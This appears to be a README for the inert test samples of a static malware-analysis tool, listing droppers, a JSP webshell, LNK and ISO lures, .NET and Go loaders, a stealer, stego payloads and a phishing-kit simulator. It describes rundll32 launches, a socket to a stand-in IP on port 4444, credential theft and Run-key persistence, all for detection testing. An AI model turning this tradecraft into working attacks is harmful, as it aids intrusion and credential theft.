| `archives/sample_inno_parts.zip` | What innounp leaves of an Inno Setup **downloader**, zipped so each part is a nested child: `embedded/CompiledCode.bin` (the compiled `[Code]`, an inert Pascal Script `IFPS` stand-in calling `DownloadTemporaryFile`, `CreateDownloadPage`, `Exec`, `ShellExec`, `RegWriteStringValue` and `URLDownloadToFileW@urlmon.dll`, with a UTF-16 URL `https://cdn-update.example.net/offers/config.json`), a binary settings blob with UTF-16 `203.0.113.47` and a telemetry URL, a language file and a 2×2 PNG. **Nested**: the `[Code]` is read (download / execute / registry findings, *downloads and runs* medium); the blob shows *binary · N string(s) read for IOCs*, the `.isl` *text · read for IOCs*, the PNG *PNG 2×2 · checked for hidden data* — no child is left "not analyzable". **IOCs**: both URLs and the IP; `urlmon.dll` is not one. |
| `archives/sample_inno_run_set.zip` | What `innounp -m` leaves of an Inno Setup installer (inert), zipped so each part is a nested child: `install_script.iss` whose `[Run]` opens `{app}\leeme.txt` and starts `{app}\factura_viewer.exe` with `FACTURA20260187`, plus the EXE, `factlib.dll` and the text. Expected: **Dynamic → ▶ Run in Dynamic (as the dropper does)** proposes `factura_viewer.exe` as main, `factlib.dll` and `leeme.txt` next to it, arguments `FACTURA20260187` (*the installer (install_script.iss) runs it*). |
| `archives/sample_nsis_exec_set.zip` | What 7-Zip leaves of an NSIS installer (inert), zipped: `[NSIS].nsi` with `ExecShell "open"` of a text and `ExecWait '"$SYSDIR\rundll32.exe" "$INSTDIR\factlib.dll",Start'`, plus the DLL and the text. Expected: **Dynamic → ▶ Run in Dynamic (as the dropper does)** proposes `factlib.dll` with the export `Start` (*the installer ([NSIS].nsi) runs it*). |

> `.exe`/`.dll` and other PE images get **static triage with pefile** (header, sections/entropy, imports grouped by behaviour, resources, signing, packer detection) and keep the generic file record (hashes, YARA, report). They are not disassembled; packed/installer PEs are **unpacked statically** (top level and inside archives/nested children) and the unpacked files analysed as children — deep RE stays with a dedicated tool. With **FLOSS** provisioned, decoded strings are mined for IOCs.

## Files without an extension (`noext/`)

The type is decided by the extension first; these have none, so they test the content-based fallbacks.

| File | What you should see |
| --- | --- |
| `noext/sample_installer` | `installers/sample_installer.msi` without its extension. It is recognised as an **MSI by its streams** (`_StringData`, `_StringPool`, `_Tables`, `_Columns`), not by its name. You get the same analysis as the `.msi`: the **MSI** tab, the 7-Zip extraction in **Nested**, and the PowerShell downloader through the scripting engine. There is no generic *file* record, and Tasks has no `7zip probe` step. |
| `noext/sample_python_hidden` | The Python stage of a trojanised installer (as a real RVTools MSI carried it): no extension, a whole HTML page as a triple-quoted docstring, then a one-line decoder function and `exec(f(b'<reversed base64 of zlib>'))`. Recognised as **Python** by the code after the docstring; the layer is peeled (`reverse → base64 → zlib`) and the `b"\\x.."` "shellcode" in it — a `jmp` over NOPs in front of an inert PE — becomes the PE itself in **Nested** (recipe `… → escaped bytes → shellcode stub → PE at +0x10`). |
| `noext/sample_archive` | A ZIP with **4 KB of junk in front** (an archive carved out of another file, or one behind an SFX stub). The app finds no signature at offset 0, so the **7-Zip probe** runs: Tasks shows `7zip probe … zip archive (recognised by 7-Zip)`. The **Archive** tab lists the entries (kind `7zip:zip`), and `instalar.bat` and `actualizador.ps1` are analysed in **Nested** (Batch / PowerShell; `198.51.100.23` and `cdn-update.example.net` appear in **IOCs**). Needs 7-Zip; without it the probe step shows *unavailable* and the file gets the generic record. |

> An unrecognised file is offered to 7-Zip only for **archive formats** (zip, 7z, rar, gzip, tar, cab, iso, arj, lzh, wim…). 7-Zip also opens OLE compound files, PE, ELF, PDF and CHM, but their raw streams are not archive entries, so those are left to their own parsers. An OOXML package without an extension is not sent to 7-Zip either.

## Java

| File | What you should see |
| --- | --- |
| `java/sample_app.jar` | An executable JAR. The **Java** tab shows the MANIFEST (`Main-Class`, and a `Premain-Class` → **Java agent** finding) and the bundled `Shell.class`, whose constant pool references `Runtime.exec`, `java.net.URL.openStream`, `ScriptEngineManager`, `defineClass`, `javax.crypto` and a stage URL — rules fire for exec/download/script-engine/defineClass/base64/crypto and the attack chain. With **CFR** + a JVM the class is decompiled to source; otherwise the constant pool carries the signal. The archive is also unpacked into the **Nested** tree. |
| `java/sample_java_dropper.jar` | The *Factura 2026-0187* Java dropper, really compiled (javac: `Visor.class` for Java 11, `Cfg.class` for Java 8). The own class reader rebuilds its pseudo-code without a JVM: the download to `%TEMP%`, `Runtime.getRuntime().exec(new String[]{"cmd.exe", "/c", "start", …})`, `ProcessBuilder` powershell, `URLClassLoader` of `factura_2026-0187.jar`, reflection (`Class.forName("java.lang.Runtime")` → `getMethod("exec")` → `invoke(… "rundll32.exe …")`), Base64 + `defineClass` of an MZ stub and a lambda opening a `Socket` to 203.0.113.47:4444; `Cfg.host()`'s StringBuilder chain folds into `https://billing-portal.example/f/2026-0187.pdf`. Findings include **java_resolved_exec**. With CFR + a JVM the *Code* view is CFR's source and says what only CFR or only the own reader found (nothing, on this sample). |
| `java/sample_webshell.war` | A WAR with a **JSP webshell** (`request.getParameter("cmd")` → `Runtime.getRuntime().exec`), a `web.xml` servlet mapping and a bundled `Shell.class`. The **Java** tab flags the JSP input + exec and the web descriptor; entries are recursed in **Nested**. |

> `.jar`/`.war`/`.ear` are ZIP packages, so they are extracted and every entry (including nested jars) is scanned recursively; loose `.class`/`.jsp` are analysed directly.

## Containers and OneNote

| File | What you should see |
| --- | --- |
| `disk-images/sample_image.iso` | An ISO9660/Joliet disk image carrying `factura.pdf.lnk` + `instalar.bat` — the **Mark-of-the-Web bypass** pattern (mount, double-click the LNK). DocuTraceX extracts the image and scans both: the **Nested** tree shows the LNK (LOLBin + hidden window, its command through the scripting engine) and the batch dropper. |
| `disk-images/sample_dll_sideloading.iso` | The same side-loading pair (`VisorFacturas.exe` + proxy `version.dll` + `LEEME.txt`) on a Joliet ISO — the Mark-of-the-Web bypass Bumblebee used: *dll_sideloading* (high). |
| `disk-images/sample_lnk_rundll32.iso` | **ISO delivery** (inert): `factura.pdf.lnk`, whose target is `rundll32.exe` with `factlib.dll,Start` and is stored only in the shortcut's IDList, as in many crafted shortcuts; the DLL next to it, and a decoy text. Expected: the shortcut's target and command in its view (*C:\Windows\System32\rundll32.exe factlib.dll,Start*); **Dynamic → ▶ Run in Dynamic (as the dropper does)** proposes `factlib.dll` with the export `Start` (*the shortcut factura.pdf.lnk launches it*). |
| `archives/sample_cabinet.cab` | A Microsoft Cabinet holding the batch dropper and the PowerShell stage-2. The CAB is unpacked (stored/MSZIP) and each entry deobfuscated in **Nested** (Batch + PowerShell tabs). |
| `archives/sample_archive.tar.gz` | A gzip tarball of the obfuscated scripts — extracted and recursed like any archive. |
| `onenote/sample_notes.one` | A **OneNote** section with two embedded `FileDataStoreObject` lures (an HTA and a VBS). The **OneNote** tab lists the carved payloads; they are then deobfuscated in **Nested** (VBScript/JavaScript/PowerShell). This is the "fake click-to-view button" technique. |

> Containers (ISO/UDF images, CAB, tar/.gz/.bz2/.xz) and OneNote are all handled as **extract → recurse**: every carried file is scanned by the right engine, wherever it hides (standalone, in an email, or nested inside another container).

## Lab: test the network checks safely

`email/phish_lab.eml` (inside the archive) is the same campaign with its link and an attached login form pointing to a **local phishing-kit simulator**:

```bash
python scripts/phish_lab.py      # serves http://127.0.0.1:8808 (Ctrl+C to stop)
```

Open the email in DocuTraceX and press **Check** on the `127.0.0.1` URL in the IOCs tab. The simulator behaves like a real kit: a bot filter (no browser headers → 404), a redirect, a Microsoft 365 look-alike login prefilled with the address from the link, an obfuscated script that "exfiltrates" to a `*.example` URL, a different page for iPhones (cloaking), and — after **Send fake credentials** — an MFA page linking to a `.docm` download. The simulator's console prints the fake identity it receives.

## Third-party

| File | Source | License |
|---|---|---|
| `excel/sample.xlsb` | [oletools](https://github.com/decalage2/oletools) `tests/test-data/excel4-macros/excel4_sample_macro.xlsb` (benign: `ALERT` + `HALT`) | BSD-2-Clause, © Philippe Lagadec |

<!-- gmzpt -->

Everything else is generated by `scripts/make_samples.py` with the builders in
`scripts/` (`officekit`, `ovba`, `cfb`, `rtfkit`, `pdfkit`, `mailkit`, `mkmsg`).

## Hex tab

The Hex tab needs no sample of its own. Use these:

| Try | With |
| --- | --- |
| **Structures**: colours and the region list | `windows-pe/sample_win32_invoice_calc.dll` shows DOS header and stub, Rich header, COFF / optional headers, data directories, section table, sections, and the import, resource, debug and relocation directories. `dotnet/sample_dotnet_loader_ml.exe` adds the .NET COR20 header, metadata and managed resources. `linux-elf/sample_elf_miner` shows ELF headers and sections. `windows-pe/sample_lief_helper.dll` has an overlay. |
| **Inspect** | Click any byte of a PE header, for example the COFF `TimeDateStamp` at `PE+8`; the panel shows it as Unix time. |
| **Decode** + **Extract as nested** | `powershell/sample_encoded_blobs.ps1`: <ol><li>Search regex `H4sI[A-Za-z0-9+/=]+`.</li><li>Recipe `base64 \| zlib` gives the config with the C2 URL.</li><li>Press *Extract as nested*.</li></ol> After the re-analysis it is a child of the case, and its URL is in IOCs. |
| **XOR** (multi-step) | `powershell/sample_xor_stager.ps1`: <ol><li>Select the blob; `base64 \| xor 696e76` (the script's key `inv`) gives the next stage. `xor auto` only finds single-byte keys.</li><li>Extract that stage as nested and open it in Hex.</li><li>Decode its inner base64 with `base64 \| zlib` to get the final `DownloadString` of `stage4.ps1`.</li></ol> |

## IOC noise checks

Indicators that must **not** appear in the IOCs tab:

- **`email/sample.eml`** — the `pedido.doc` attachment is RTF sent as `application/msword`:
  - emldump's dump of that part is RTF markup and hex padding, so it is not mined;
  - nothing like `\\d}}{\fldrslt` or `0000…ffff…` should show up;
  - the RTF itself is analysed as a nested child, and its real URLs and paths still appear.
- **`android/sample_native_libs.apk`** — the same `libapp.so` is built for two ABIs (`lib/arm64-v8a`, `lib/x86_64`):
  - **Components:** two tabs, **ELF · libapp.so · arm64-v8a** and **ELF · libapp.so · x86_64**.
  - **IOCs:** none of its `DT_NEEDED` libraries (`liblog.so`, `libc.so`, `libm.so`…) are "domains" (`.so` is also a ccTLD).
  - **IOCs:** the `::` string is not an IPv6.
- **`email/sample.eml`, `email/sample.msg`, `word/sample.docm`, `pdf/sample.pdf`, `word/sample.rtf`**:
  - olevba's description "May run PowerShell commands" is not a command;
  - the smuggling page's `a.download = …` is not the domain `a.download`;
  - the MD5s that rtfobj prints for the objects it carves (`MD5 = '…'`) are not hashes of the sample.
- **`javascript/sample_marker_drop.js`**: the dropper writes a 1-byte lock file and a real `upd.ps1`. Only the `.ps1` becomes a nested child. Tiny non-code drops and stages (markers, counters, "ok") are not stages; short code (a `.bat` with `start x.exe`) still is.
- **`batch/sample_ioc_noise.bat`** — signed-MSI / bundled-runtime noise is dropped: CA hosts (`crl3.digicert.com`, `sectigo.com/CPS`),
  CPython license hosts (`www.pythonlabs.com`), code members (`builtins.id`, `self.af`, `os.py`, `1.invalid`, `action.name`),
  MSI properties (`[RuntimeVsdnetRTName].NET`), OID tails (`1.3.6.1`), build-agent paths (`D:\a\1\s\…`), `cmd = 'LIST'`, `nc += prev`.
  Real indicators (`billing-portal.example`, `C:\Users\Public\…`) still appear. FLOSS strings of a PE are never mined for hash-like values (GUIDs / constants), and `system.net`, `16.10.0.0` (versions), `myapplication.app` (VS manifest) are not IOCs. Also dropped in real MSIs: certificate serials /
  thumbprints / issuers, hex blobs split in lines, minified-JS members (`e.top`, `this.data`).
- **Any PE / ELF analysed with capa** — capability and ATT&CK names ("query or enumerate registry key", "Query Registry") are not commands.

## Go binaries (Components → Go)

The **`go/`** folder of `samples.zip` holds inert Go-like binaries: binkit stubs
whose only code is `ret`, carrying the Go structures in their real layouts —
BuildInfo (inline strings, Go 1.18+), pclntab (magic `0xfffffff1`, Go 1.20+) with
its function names, moduledata pointing back at it and the Go build ID. Built by
`go_samples()` in `scripts/make_samples.py`.

| Sample | What it shows |
| --- | --- |
| `go/sample_go_agent` | ELF, stripped (no symbols / DWARF): **Confirmed**, `go1.22.5`, module `example.com/invoicesync`, 2 dependencies, build settings (`-ldflags="-s -w -H=windowsgui"`, `CGO_ENABLED=0`) |
| `go/sample_go_agent.exe` | the same as a PE (pclntab in `.rdata`, Go build ID string) |
| `go/sample_go_agent_debug` | not stripped (symbol table + DWARF) |
| `go/sample_go_damaged_buildinfo` | BuildInfo corrupted: still **Confirmed** from pclntab + moduledata + build ID, flagged *metadata altered* |
| `go/sample_go_garble` | package names renamed like Garble does: *Garble-style names* finding |
| `go/sample_go_hidden_pclntab` | A Go implant as garble or a modified toolchain leaves it (inert ELF): **no pclntab magic, BuildInfo unreadable**, only the Go runtime's own messages (`runtime.main not on m0`, `sweep increased allocation count`, `GODEBUG`…), which garble's `-literals` does not touch. **Go** tab: *Likely* (runtime messages + runtime), traits *pclntab missing* and *garble*: function names and config are not readable statically. Real garbled Sliver builds came out *Not detected* before. |

GoReSym (the contrast tool) only accepts real Go binaries, so on these stubs it
reports *no valid pclntab found* — the Go tab shows that next to the own parser's
result. Any real Go program (`go build`) is identified the same way, and GoReSym
agrees on it.

## Code analysis (Go → Functions / Code, and the Code tab)

Two binaries with a few **real x86-64 functions** (hand-encoded, never run) so
the code analysis has something to show: `main` → a XOR loop that decodes a
buffer in place → a function that hands the invoice C2 URL
(`https://cdn-update.example.net/invoice/sync`) to an HTTP call. Built by
`code_samples()` in `scripts/make_samples.py`. Needs Rizin + rz-ghidra
(Diagnostics → Retry *rizin*).

| Sample | What it shows |
| --- | --- |
| `go/sample_go_code.exe` | Go PE whose pclntab really maps `main.main`, `main.decryptConfig`, `main.beacon`, the closure `main.main.func1` and `net/http.(*Client).Do`: the names come back in Functions / Code and in the pseudocode; `main.beacon` ranks first (*communications* + URL, read as a Go string: pointer + length), `main.decryptConfig` is flagged as a XOR loop. **Call graph**: `main.main` (*entry · goroutine · defer*) launches `main.main.func1` with `go` (dashed edge), which calls `main.beacon`; the path *main.main → main.main.func1 → main.beacon → net/http.(\*Client).Do* is listed, and the CFG of `main.decryptConfig` shows its loop (back edge). **Resources**: a `go:embed` file system with `assets/config.json` (C2 URL + `203.0.113.47`) and `assets/readme.txt`, a self-signed certificate for `cdn-update.example.net` (its key was never kept) and a gzip-compressed invoice note — the files are analysed as nested children and their IOCs land in the IOCs tab; **Dependencies** shows both declared modules as *no code found*. **Types**: the method `main.(*Config).load` gives the type `main.Config` (from the function table — GoReSym refuses these stubs (the Go tab shows that as an ℹ note: DocuTraceX read the pclntab); on a real Go build it adds every struct with its fields, the interfaces and the source file paths). **Crypto**: `main.openConfig` calls `crypto/aes.NewCipher` → `cipher.NewGCM` → `gcm.Open` with a 32-byte key and a 12-byte nonce it points at: both are listed as key material and the sealed config is **decrypted statically** (AES-256-GCM, authenticated) to the C2 JSON (`cdn-update.example.net`, `203.0.113.47:8443`) — its IOCs land in the IOCs tab; `main.decryptConfig`'s XOR loop (key `0xa5`) gives `sleep=60;jitter=15;id=INV-0413;x`; the AES S-box and SHA-256 constants are found too. **Capabilities**: `main.runCmd` (`os/exec.Command` + `cmd.exe /c whoami /all`) → *Command execution* T1059; `main.persist` (`registry.OpenKey` / `SetStringValue` + the `CurrentVersion\Run` key) → *Run key persistence* T1547.001; `main.beacon` → *HTTP(S) communication* T1071.001 (reachable from `main.main` through the goroutine); the two static decryptions → T1140 — the high-confidence ones are findings. The stubs only `ret`: nothing is written to the registry and no command exists to run. **Garble**: `main.main.func2` is a closure built like Garble's `-literals` output (encoded bytes on the stack, a key that changes every byte, then `runtime.slicebytetostring`); only that routine is emulated, on a simulated CPU in a separate process, and it gives `C:\ProgramData\InvoiceSync\agent.exe` (Strings → source *Garble (emulated)*, and the IOCs). **Interfaces**: `main.useConfig` loads an itab and calls its first method through a register — the call is resolved to `main.(*Config).load` (dotted edge in Call graph, listed in Code). **Func values** (phase 5): `main.runHook` loads a funcval and calls its `fn` through a register — resolved to `main.beacon` (dotted edge, *func value / closure call(s) resolved* in Code). **Source lines** (phase 2): every function carries its `file:line` from pclntab (`main.go:12` for `main.main`, `crypto.go` for the decryption routines, the Go toolchain / module cache for library code), and Types → *Source files* shows **Built by** `facturacion` · project `C:/Users/facturacion/dev/invoicesync` — also an info finding `go:build_paths` (built without `-trimpath`). Analysing the same file again in another case reuses the code analysis (*cached*). Its read-only data also holds a **PowerShell stager** and an **HTML invoice template** as Go string literals: Code → *Resources* lists them under *Scripts and templates in string literals*, the PowerShell one is carved (`.ps1`) and analysed as a nested child (`code:embedded_script`), and *Dependencies* lists the standard-library packages that say what it can do (`os/exec`, `net/smtp`, `html/template`, `crypto/aes`…). **C2** (on demand): a *Go implant* configuration exported from the Go analysis — `https://cdn-update.example.net/invoice/sync` and `203.0.113.47` from the `go:embed` config (high), the URL used by `main.beacon`, which calls `net/http` (medium) — each with where it came from (`c2:go`). **Phase 8**: `main.loadSecret` derives its key with `pbkdf2.Key("InvoiceSync-2026!", salt, 4096, 32, sha256.New)` and opens an AES-256-GCM blob — the key is **derived statically** (Crypto → *Key derivation*: PBKDF2-HMAC-SHA256, 4096 iterations) and the payload is **decrypted and then decompressed** (*AES-GCM … with a PBKDF2-derived key → gzip*) to a second C2 JSON (`relay.invoice-sync.example`, `198.51.100.88:443`); *Functions using cryptography* shows the route from the entry point (*main.main → main.main.func1 → main.loadSecret*). |
| `windows-pe/sample_code_loader.exe` | native PE32+ (not Go): Components → **Code** — 3 functions (Crypto decodes the XOR-encoded buffer), the one calling `InternetOpenA` / `InternetOpenUrlA` with the URL first, the XOR loop second; APIs lists the wininet imports with the function that calls them |
| `windows-pe/sample_rust_strings.exe` | x64 PE laid out like a **Rust** binary: its strings back to back in `.rdata` with no NUL (and the `&str` slices pointing at them in `.data`). FLOSS identifies **rustc 1.74.0** and splits the 7 strings (the Binary tab's FLOSS line says *7 rust (split)*): the C2 URL `https://facturas-cdn.example/gate.php`, the user agent, the cargo crate path (`reqwest-0.11.27`) and the author's `C:\Users\builder\proyectos\factura-loader\src\main.rs` come out whole, and the IOCs get the URL as it is — not run into the next string (`…/gate.phpC:\Users…`), as the plain strings read the blob. Works without binary2strings (no Windows wheel): DocuTraceX's Python stand-in does the same. The **Rust** tab shows rustc 1.74.0, 4 crates with their role (`reqwest` HTTP, `obfstr` string obfuscation, `aes-gcm` encryption, `sysinfo` reconnaissance), the build user `builder` and the project `factura-loader` (`src\\main.rs`, `src\\modules\\exfil.rs`); findings *Rust crates for string obfuscation* (medium), *HTTP client and encryption* (low), *Build machine user*. |
| ↳ Decompile all (background) | Analyse it with `DOCUTRACEX_CODE_DECOMPILE=1` (only the top function decompiled automatically): **Functions** shows *Decompile all 2 without pseudocode*. The job runs on the server (one Rizin session per 5 functions), the list gets its **C** badges as chunks land, and the tab can be left and re-opened (progress and *Stop* while running; *last run: 2 decompiled* after). Functions the automatic pass left as *too large* get their own *Decompile the N large function(s)* button. |

## Images with a hidden file (any image of a case)

Every image that reaches **Nested** (archive members, attachments, resources,
extracted objects) and the case's own file when it is an image are decoded
(Pillow) and their pixels read the ways loaders write them: bytes by rows /
columns in RGB · BGR · RGBA · ARGB · BGRA, and LSB (1–2 low bits) by rows /
columns, MSB / LSB first; each stream as it is, after a 4-byte length, as
Base64, compressed, single-byte XOR, or XOR / AES with the keys of a carrying
.NET assembly. Only a **well-formed** file is kept (PE, ELF, Mach-O, ZIP, 7z,
RAR, gzip, PDF, OLE, shebang / PowerShell script), cut to its real size.

| Sample | What it shows |
| --- | --- |
| `archives/sample_stego_invoice.zip` | `factura_scan.png` (noise-like picture) hides an inert ELF in the low bit of R, G, B (*LSB1 RGB, MSB first*): **Nested** → the PNG has the child `factura_scan.pixels.elf` and the finding *ELF hidden in the pixels of the image* (high, T1027.003); the ELF's string `cdn-update.example.net` reaches the IOCs. `leeme.txt` is plain. |
| `images/sample_logo_appended.png` | a real 48×24 logo with an inert PE **appended after `IEND`**, XOR-ed with `0x5c`: child `…hidden.exe` (*appended after the image end (offset …): XOR 0x5c*). Same check after a JPEG `FFD9`, a GIF trailer or a BMP's declared size. |
| `windows-pe/sample_rcdata_loader.exe` | native PE (no .NET): `RT_RCDATA/CFG` holds a **Base64**-encoded inert PE and `RT_RCDATA/LOGO` is a BMP with an inert ELF in its pixels → two children, `…RT_RCDATA_CFG.exe` and `…RT_RCDATA_LOGO.elf`, finding *hidden in the resource …* (`RT_BITMAP` is rebuilt as a BMP file first). |

The sweep also looks at **every image the case extracted** even when it is not a
child (Office media, PDF / OneNote images…), with the **strings of the whole case
as keys** (.NET literals, strings decrypted statically, .resources values), and a
**stage loop** analyses each new stage: a .NET stage hidden in a Bitmap is analysed
as .NET and its own resources / hidden files are queued again (up to 4 rounds) — e.g.
`make_samples.dotnet_bitmap_loader_exe(make_samples.dotnet_stealer_exe())` ends with
the stealer's SMTP settings decrypted.

## QR codes outside PDFs and email attachments

PDF pages and the image attachments of an email were already read. Now every other
image is too: the case's own file when it is an image (its **QR** tab), and every
image child in **Nested** — Office / OneNote media, images in PE resources,
archive members, images written as base64 `data:` URIs in an HTML / SVG (or the
email's HTML body) and the `\pict` pictures of an RTF, which become children of
their own. Images under 40 px a side (icons) are skipped. A code that opens a URL
is the finding *QR phishing* (high); its text joins the IOCs. Each sample points
to its own inert URL, `https://portal-facturas.example/qr/<where>?f=2026-0187`.

| Sample | What it shows |
| --- | --- |
| `images/sample_qr_factura.png` | the file is the QR: **QR** tab with the code, finding *QR code … opens a URL* (`/qr/imagen`). |
| `word/sample_qr_factura.docx` | the QR is `word/media/image1.png`: **Nested** → the Office media child carries a *QR →* badge and the finding (`/qr/docx`). |
| `html/sample_qr_datauri.html` | the QR is an `<img src="data:image/png;base64,…">`: child `datauri-1.png` (`/qr/html`). |
| `word/sample_qr_pict.rtf` | the QR is an RTF picture (`{\pict\pngblip …hex…}`): child `pict-1.png` (`/qr/rtf`). |

## Origin fingerprints (shown per file, never correlated)

Values the machine or the kit that built a file leaves in it, in an *Origin fingerprints*
table with what each one tells. All values below are invented.

| Sample | What it shows |
| --- | --- |
| `word/sample_fingerprints.docm` | **Metadata**: Word document GUID `{3F2B7C1A-…}` (w15) and ID `5A1C3E7B` (w14), `rsidRoot` and 3 rsids; VBA project GUID, *compiled on 64-bit Windows*, locale `0x0409 (en-US)`, code page 1252, p-code version `0xFFFF` (*written by a tool, not saved by Office*). |
| `excel/sample_fingerprints.xlsx` | Excel build (`rupBuild=27425`) and document GUID `8_{9C4E2A71-…}`. |
| `pdf/sample_fingerprints.pdf` | **Metadata**: trailer `/ID`, XMP DocumentID / InstanceID / OriginalDocumentID, *derived from*, history of 2 saves and their software — the XMP is in a FlateDecode stream. The `/ID` values are shown as fingerprints but are **not hash IOCs**, and neither are the PDF's own MD5 / SHA-1 / SHA-256 that peepdf reports. |
| `shortcuts/sample_fingerprints.lnk` | **Shortcut**: MAC `00:0C:29:A1:B2:C3 — VMware virtual NIC` and the object-ID time `2026-10-28 08:15:00 UTC` from the tracker block (machine `fin-pc07`). |
| `shortcuts/sample_lnk_hidden_args.pdf.lnk` | A `.lnk` lure written field by field with DocuTraceX's own MS-SHLLINK writer: target `cmd.exe`, a working directory **declared longer than the 260 characters Windows reads** (naive readers swallow the arguments into it), arguments that start with **300 spaces**, a PDF-named description and Edge icon, minimised window, environment / property store / known-folder blocks, an invented tracker (machine `fact-pc12`, VMware MAC) and volume (`FACTURAS`, serial `0x1a2b3c4d`), and an **MZ+text stub appended** after the last block, which the arguments carve out with `findstr` and run with `rundll32`. The **Shortcut** tab shows `lnk_truncated_string`, `lnk_padded_arguments`, `lnk_appended_data`, the LOLBin / hidden-window / double-extension rules and the command through the batch engine; LnkParse3 reads the same fields (compared). Inert: `*.example`, RFC 5737. |

## HTML and SVG pages (HTML tab)

Preview rendered offline (JavaScript off, every request blocked), structure, phishing rules,
the victim's prefilled address (email IOC tagged *victim*) and QR codes drawn with HTML / SVG.
Needs Chromium (provisioned for the network checks).

| Sample | What it shows |
| --- | --- |
| `html/sample_phish_factura.html` | Credential page: title names `portal-facturas.example`, the form posts to `recogida-datos.example` (*names one domain but sends to another*); victim `ana.garcia@cliente-ejemplo.example` prefilled (field value, and Base64 in a variable) → **Victim** table and the IOC tag; a script sends the typed fields to a chat-bot relay (*sent by script*, *exfiltration*); anti-analysis (right-click, F12, `ipapi.co`, Turnstile); remote CSS / logo / favicon in **Resources**; a **QR drawn with table cells** read from the preview (`/qr/tabla`). |
| `html/sample_phish_loader.html` | The same page as `document.write(atob("…"))` in an empty page: *loader page*, **recovered layer 1 (base64 literal)**, and the preview / QR / victim of the recovered page. |
| `html/sample_qr_drawn.svg` | A QR made of `<rect>` elements (no image): read from the preview (`/qr/svg`). |

## .NET assemblies (Components → .NET)

Built by `dotnet_samples()` in `scripts/make_samples.py` with `scripts/dnkit.py`
(a small CLR metadata writer): well-formed tables and heaps; method bodies are
tiny inert IL (`ldstr` / `call` / `ret`) that is only disassembled, never run.

| Sample | What it shows |
| --- | --- |
| `dotnet/sample_dotnet_loader.exe` | `InvoiceViewer` 2.1.0.0 (runtime v4.0.30319, entry `InvoiceViewer.Program::Main`): **P/Invoke** `kernel32!VirtualAlloc` + `CreateThread` (finding *shellcode loading / injection*), framework APIs `WebClient.DownloadData`, `Assembly.Load` (finding), `RegistryKey.SetValue`, `RijndaelManaged.CreateDecryptor`; the **ConfuserEx** marker attribute (finding *obfuscator*); an AES-encrypted resource `stage2.bin` (high entropy) and a Costura-embedded `costura.invoicehelper.dll.compressed` — both resources are extracted and analysed as **nested** children (Costura's is deflated first, giving an inert `MZ`+text `invoicehelper.dll`); user strings with the C2 URL and `203.0.113.47` (IOCs) |
| ↳ CIL (phase 2) | **Methods of interest**: `InvoiceViewer.Program::LoadStage` (loader + network: `WebClient::.ctor` → `DownloadData` → `Assembly::Load`, loads the C2 URL) first, then `Program::Main` (persistence: `RegistryKey::SetValue` with the `…\CurrentVersion\Run` key). The `Assembly.Load` finding names the method; the IOCs carry the method as provenance. |
| ↳ `.resources` | `InvoiceViewer.Properties.Resources.resources` is opened (ResourceReader v2): entry `UpdateHost` = `cdn-update.example.net` (IOC, provenance `resources › UpdateHost`) and the `byte[]` entry `invoice_stage3` — an inert `MZ`+text stub, finding *PE embedded in managed resource*, extracted as the nested child `…invoice_stage3.exe`. |
| ↳ Strings decrypted statically (phase 2b) | `Program::Configure` passes two encrypted literals to `StringCipher::Decrypt` (CIL: `FromBase64String`, `CreateDecryptor`, `xor`, key literal `InvoiceSync2024`) and `StringCipher::Unmask` (`FromBase64String`, `xor`, key `inv`). **Strings** tab → *Decrypted statically*: `smtp.billing-portal.example` (AES-128-CBC, key MD5("InvoiceSync2024")) and `203.0.113.47:587` (Base64 + XOR "inv"); finding *encrypted strings decrypted statically* (T1140); both are IOCs with provenance `decrypted › InvoiceViewer.Program::Configure`. |
| ↳ Static arrays + encrypted resource | `Configure` also passes a static `byte[48]` (`ldtoken` + `RuntimeHelpers.InitializeArray`, data at a FieldRVA) to `Unmask` → `https://cdn-update.example.net/invoice/sync/gate` (*byte[] + XOR key "inv"*). `StringCipher::OpenStage` reads `stage2.bin` with a static 16-byte key and `CreateDecryptor`: the resource is **decrypted statically** (AES-128-CBC, iv 0) into the nested child `…stage2.bin.decrypted.exe` (inert `MZ`+text), finding *encrypted resource decrypted statically* (high). |
| `dotnet/sample_dotnet_stealer.exe` | `InvoiceMailSync` 1.4.0.0, an AgentTesla-like stealer: credential paths plain (Chrome *Login Data*, Firefox *logins.json*), exfiltration settings AES-256-CBC encrypted (key SHA-256("MailSync#Builder")) and decrypted by `Settings::Dec`. **.NET → Strings → Decrypted statically**: `smtp.billing-portal.example`, `accounts@billing-portal.example`, `587`. **C2 / Beacons**: *AgentTesla-like stealer*, SMTP `smtp.billing-portal.example:587`, account `accounts@billing-portal.example` — method says *settings decrypted statically by the .NET analysis*. |
| `dotnet/sample_dotnet_resource_loader.exe` | `InvoiceLauncher` 1.0.3.0, the **AES resource loader** in front of many XWorm / AgentTesla builds: the `.resources` entry `Client` is the next stage (the inert `c2/xworm/sample_xworm_named.exe`) encrypted with AES-128-ECB and MD5 of a key string. The key is **not in the decrypting method** (`Stage::Open`, RijndaelManaged + MD5): the class' static constructor keeps it (`Stage::.cctor` ldstr `Fx7InvoiceLaunch2026`). **Resources**: finding *encrypted resource … › Client decrypted statically → exe* (high, T1140), nested child `…Client.decrypted.exe` (recipe *decrypt: AES-128 ECB*). **C2**: the XWorm config of the second stage (`invoice-sync.example.net:7000`, `203.0.113.47:7000`). |
| `dotnet/sample_dotnet_crypter_chain.exe` | `InvoiceRental` 3.2.0.0, the **three-stage crypter** seen in front of NanoCore and AgentTesla. (1) `Rental::InitializeComponent` decrypts the `.resources` entry `mn` with an **inline RC4** (256-entry table, `& 255`, `xor`) and the literal key `R7E4NT2026INV8QK5` → stage 2, an inert PE stub. (2) `Main` hands stage 2 the Bitmap name and its XOR key **as hex text** (`505658` = "PVX", `7a1e5c`). (3) The Bitmap `PVX` holds the last stage (the inert `c2/xworm/sample_xworm_named.exe`) column by column, BGRA bytes, with a 4-byte length first and a 3-byte XOR. Every column ends in **empty pixels** that the loader skips. **Resources**: *encrypted resource … › mn decrypted statically → exe* (RC4); *EXE hidden in the pixels of the Bitmap … › PVX*. The XOR key is **recovered from the zeros of the DOS header** when the assembly doesn't have it, and streams with padding holes are rejected. **C2**: the XWorm config of the last stage. |
